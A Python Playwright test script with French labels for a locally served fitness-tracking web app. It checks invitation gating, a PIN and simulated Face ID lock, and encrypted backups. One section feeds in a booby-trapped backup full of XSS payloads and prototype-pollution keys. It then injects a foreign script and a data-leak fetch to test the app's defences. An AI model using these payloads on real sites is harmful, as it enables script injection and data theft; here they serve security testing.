import asyncio,json
from playwright.async_api import async_playwright
U='http://localhost:8199/4thewin/';CODE=json.load(open('invitation.json'))['code'];INV=CODE[:5]+'-'+CODE[5:]
IP='Mozilla/5.0 (iPhone; CPU iPhone OS 18_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.0 Mobile/15E148 Safari/604.1'
async def main():
  async with async_playwright() as p:
    b=await p.chromium.launch();er=[];im=open('/tmp/mach.jpg','rb').read()
    def ok(n,v,x=''):print(('OK ' if v else 'KO ')+n,x if not v else '')
    async def ctx(sa=True,seed=None):
      c=await b.new_context(viewport={'width':390,'height':844},device_scale_factor=2,user_agent=IP,has_touch=True,service_workers='block',accept_downloads=True);await c.grant_permissions(['clipboard-read','clipboard-write'])
      async def rt(r):
        if any(x in r.request.url for x in('meteo','met.no','openfood')):await r.abort()
        else:await r.fulfill(status=200,body=im,headers={'content-type':'image/jpeg'})
      await c.route(lambda u:'localhost' not in u,rt)
      await c.add_init_script(('Object.defineProperty(navigator,"standalone",{get:()=>true});' if sa else '')+'delete Navigator.prototype.share;'+(f"if(!localStorage.s0){{localStorage.s0=1;localStorage['4thewin_v2']={json.dumps(seed)}}}" if seed else ''))
      g=await c.new_page();g.on('pageerror',lambda e:er.append(str(e)[:300]));g.on('console',lambda m:er.append(m.text[:200]) if 'Content Security' in m.text or 'Refused' in m.text else None);return c,g
    async def shot(g,n):await g.wait_for_timeout(200);await g.screenshot(path=f'/tmp/s_{n}.png')
    async def pin(g,c):
      for d in c:await g.locator(f'[data-a=lkk][data-n="{d}"]').click()
      await g.wait_for_timeout(900)
    # inconnu
    c,g=await ctx(False);await g.goto(U);await g.wait_for_timeout(400);ok('inconnu : bloqué',await g.locator('#ivc').count()==1 and await g.locator('.stl').count()==0);await shot(g,'gate')
    await g.fill('#ivc','ABCDE-FGHJK');await g.locator('[data-a=ivgo]').click();await g.wait_for_timeout(700);ok('mauvais code refusé',await g.locator('#ivc').count()==1)
    ok('code absent du fichier',CODE not in open('gh/4thewin/index.html').read() and INV not in open('gh/4thewin/index.html').read())
    # invité : lien, installation, puis appli
    c,g=await ctx(False);await g.goto(U+'#i='+INV);await g.wait_for_timeout(1000);ok('lien : page d’installation',await g.locator('.stl li').count()==4);await shot(g,'inst');await g.locator('[data-a=cpprog]').click();t=await g.evaluate("navigator.clipboard.readText()");ok('invitation copiée',INV in t,t)
    c,g=await ctx();await g.goto(U);await g.wait_for_timeout(300);await g.fill('#ivc',t);await g.locator('[data-a=ivgo]').click();await g.wait_for_timeout(900);ok('invité : accueil',await g.locator('[data-a=wgo]').count()==1);await shot(g,'bienv');await g.locator('[data-a=wgo]').click();await g.reload();await g.wait_for_timeout(400);ok('reste ouvert ensuite',await g.locator('.hd1').count()==1)
    await g.evaluate("A.share()");await g.wait_for_timeout(700);ok('QR',await g.locator('.qrb svg path').count()==1);await shot(g,'part');await g.locator('[data-a=sendprog]').click();await g.wait_for_timeout(200);t=await g.evaluate("navigator.clipboard.readText()");ok('lien avec programme','#i='+INV+'&p=' in t,t[:200])
    c,h=await ctx(False);await h.goto(t[t.index('http'):].replace('https://haitame08.github.io/',U));await h.wait_for_timeout(1000);ok('programme + invitation',await h.evaluate("!!SHP&&D.inv.length===10") and await h.locator('.stl').count()==1)
    # utilisateur actuel : rien ne change
    old=json.dumps({'v':2,'nom':'Alex','ses':[]});c,g=await ctx(seed=old);await g.goto(U);await g.wait_for_timeout(500);ok('toi : pas bloqué',await g.locator('.hd1').count()==1)
    await g.evaluate("A.share()");await g.fill('#shc',INV.lower());await g.locator('[data-a=shcok]').click();await g.wait_for_timeout(1200);ok('ton code pour partager',await g.locator('.qrb').count()==1);await g.evaluate("closeS()")
    # verrou + Face ID simulé
    s=await c.new_cdp_session(g);await s.send('WebAuthn.enable');a=(await s.send('WebAuthn.addVirtualAuthenticator',{'options':{'protocol':'ctap2','transport':'internal','hasResidentKey':True,'hasUserVerification':True,'isUserVerified':True,'automaticPresenceSimulation':True}}))['authenticatorId']
    await g.evaluate("A.settings()");await g.locator('[data-a=sec]').click();await g.wait_for_timeout(200);await shot(g,'sec0');await g.locator('[data-a=secon]').click();await shot(g,'code');await pin(g,'123456');ok('code trop simple refusé',await g.evaluate("!LK"));await pin(g,'284615');await pin(g,'284615');ok('verrou posé',await g.evaluate("!!LK&&!JSON.stringify(LK).includes('284615')"));await shot(g,'fa');await g.locator('[data-a=secface]').click();await g.wait_for_timeout(600);ok('Face ID enregistré',await g.evaluate("!!LK.c"));await shot(g,'sec1')
    await s.send('WebAuthn.setUserVerified',{'authenticatorId':a,'isUserVerified':False})
    await g.evaluate("closeS();D.nom='Secret';save()");await g.reload();await g.wait_for_timeout(500);ok('verrouillé au démarrage',await g.locator('.lock').count()==1 and 'Secret' not in await g.evaluate("document.body.innerText"));await shot(g,'lock')
    await g.evaluate("A.settings();A.tab({k:'food'})");ok('rien derrière le verrou',await g.locator('.lock').count()==1 and await g.locator('.ov').count()==0)
    await pin(g,'111111');await shot(g,'lock2');ok('mauvais code',await g.locator('.lock').count()==1)
    for i in range(4):await pin(g,'222222')
    ok('attente après 5 essais',await g.evaluate("lkwait()>20"));await shot(g,'wait');await pin(g,'284615');ok('même le bon code attend',await g.locator('.lock').count()==1);await g.reload();await g.wait_for_timeout(300);ok('attente gardée après relance',await g.evaluate("lkwait()>10"));await g.evaluate("LK.u=0;LK.f=0");await pin(g,'284615');ok('bon code ouvre',await g.locator('.hd1').count()==1)
    await s.send('WebAuthn.setUserVerified',{'authenticatorId':a,'isUserVerified':True});await g.reload();await g.wait_for_timeout(1800);ok('Face ID ouvre',await g.locator('.hd1').count()==1)
    await g.evaluate("LK.d=0;LK.c=null;LKA=NOW()-1000;relock()");ok('reverrouille au retour',await g.locator('.lock').count()==1);await pin(g,'284615')
    await g.evaluate("begin(0,'0','ok');LKA=NOW()-600000;relock()");ok('pas pendant une séance',await g.locator('.lock').count()==0);await g.evaluate("D.cur=null;V.t='home';save();render()")
    await g.evaluate("localStorage.removeItem('4thewin_v2_lk')");await g.reload();await g.wait_for_timeout(700);ok('verrou retrouvé si le stockage est vidé',await g.locator('.lock').count()==1);await pin(g,'284615')
    # sauvegarde chiffrée
    await g.evaluate("A.export()");await g.fill('#epw','monmotdepasse');await shot(g,'exp');await g.locator('[data-a=expgo]').click();await g.locator('[data-a=expsh]').wait_for();
    async with g.expect_download() as dl:await g.locator('[data-a=expsh]').click()
    f=open(await (await dl.value).path()).read();ok('fichier illisible','Secret' not in f and '"enc":1' in f)
    await g.evaluate("t=>importT(t)",f);await g.fill('#dpw','mauvais00');await g.locator('[data-a=decgo]').click();await g.wait_for_timeout(1500);ok('mauvais mot de passe',await g.locator('#dpw').count()==1);await g.fill('#dpw','monmotdepasse');await g.locator('[data-a=decgo]').click();await g.locator('[data-a=impok]').click(timeout=8000);ok('restaurée',await g.evaluate("D.nom==='Secret'&&D.inv.length===10"))
    # sauvegarde piégée et script étranger
    await g.evaluate("""()=>{const x='"><img src=x onerror="window.PWN=1"><script>window.PWN=1</scr'+'ipt>';importT(JSON.stringify({v:2,wel:1,nom:x,ph:'javascript:alert(1)',prog:[{id:x,n:x,t:x,f:x,b:[{k:'9e9',r:x,x:['dim',x,'dim'],o:{dim:{t:x,g:x}}},7]}],ses:[{date:'2026-12-20',at:x,t:x,n:x,ex:[{e:x,s:[{w:x,r:8},{w:20,r:5}]},{e:'dcm',s:'z'}],pr:[x]},{date:x,ex:[]}],food:{'2026-12-26':[{n:x,k:x,q:x,m:x}],[x]:[1]},hab:[{id:x,n:x}],mine:[[x,1,1,1,1,x,x,null,'https://evil',x],5],loc:{n:x,la:x,lo:2},cal:{'2026-12-27':x},j:{'2026-12-26':{t:[{x},3]}},rep:[{n:x,i:[{n:x}]}],br:[x],cx:{[x]:[x]},ry:x,hide:{[x]:x},pr:{obj:x},__proto__:{a:1}}))}""");await g.wait_for_timeout(200);await g.locator('[data-a=impok]').click()
    for t in ('home','prog','food','stats'):await g.evaluate(f"A.tab({{k:'{t}'}})");await g.wait_for_timeout(80)
    await g.evaluate("V.stat='hist';render();A.seance({i:0});A.moi();closeS()");ok('sauvegarde piégée sans effet',await g.evaluate("!window.PWN"))
    n=len(er);await g.evaluate("document.querySelector('#app').innerHTML='<img src=x onerror=\"window.PWN=1\">';const q=document.createElement('script');q.textContent='window.PWN=2';document.body.append(q);const z=document.createElement('script');z.src='https://example.com/a.js';document.body.append(z);fetch('https://example.com/?vol').catch(()=>{window.BLOQ=1})");await g.wait_for_timeout(400);ok('script étranger et fuite bloqués',await g.evaluate("!window.PWN&&window.BLOQ===1"));del er[n:]
    # code oublié
    await g.reload();await g.wait_for_timeout(500);await g.locator('[data-a=lkforgot]').click();await shot(g,'oubli');await g.locator('[data-a=lkwipe]').click();await g.locator('[data-a=lkwipe2]').click();await g.wait_for_timeout(700);ok('effacé, sans redemander d’invitation',await g.evaluate("!LK&&!D.wel&&!localStorage['4thewin_v2_lk']") and await g.locator('[data-a=wgo]').count()==1);await g.reload();await g.wait_for_timeout(600);ok('et toujours effacé',await g.locator('.lock').count()==0)
    print('erreurs',er);await b.close()
asyncio.run(main())
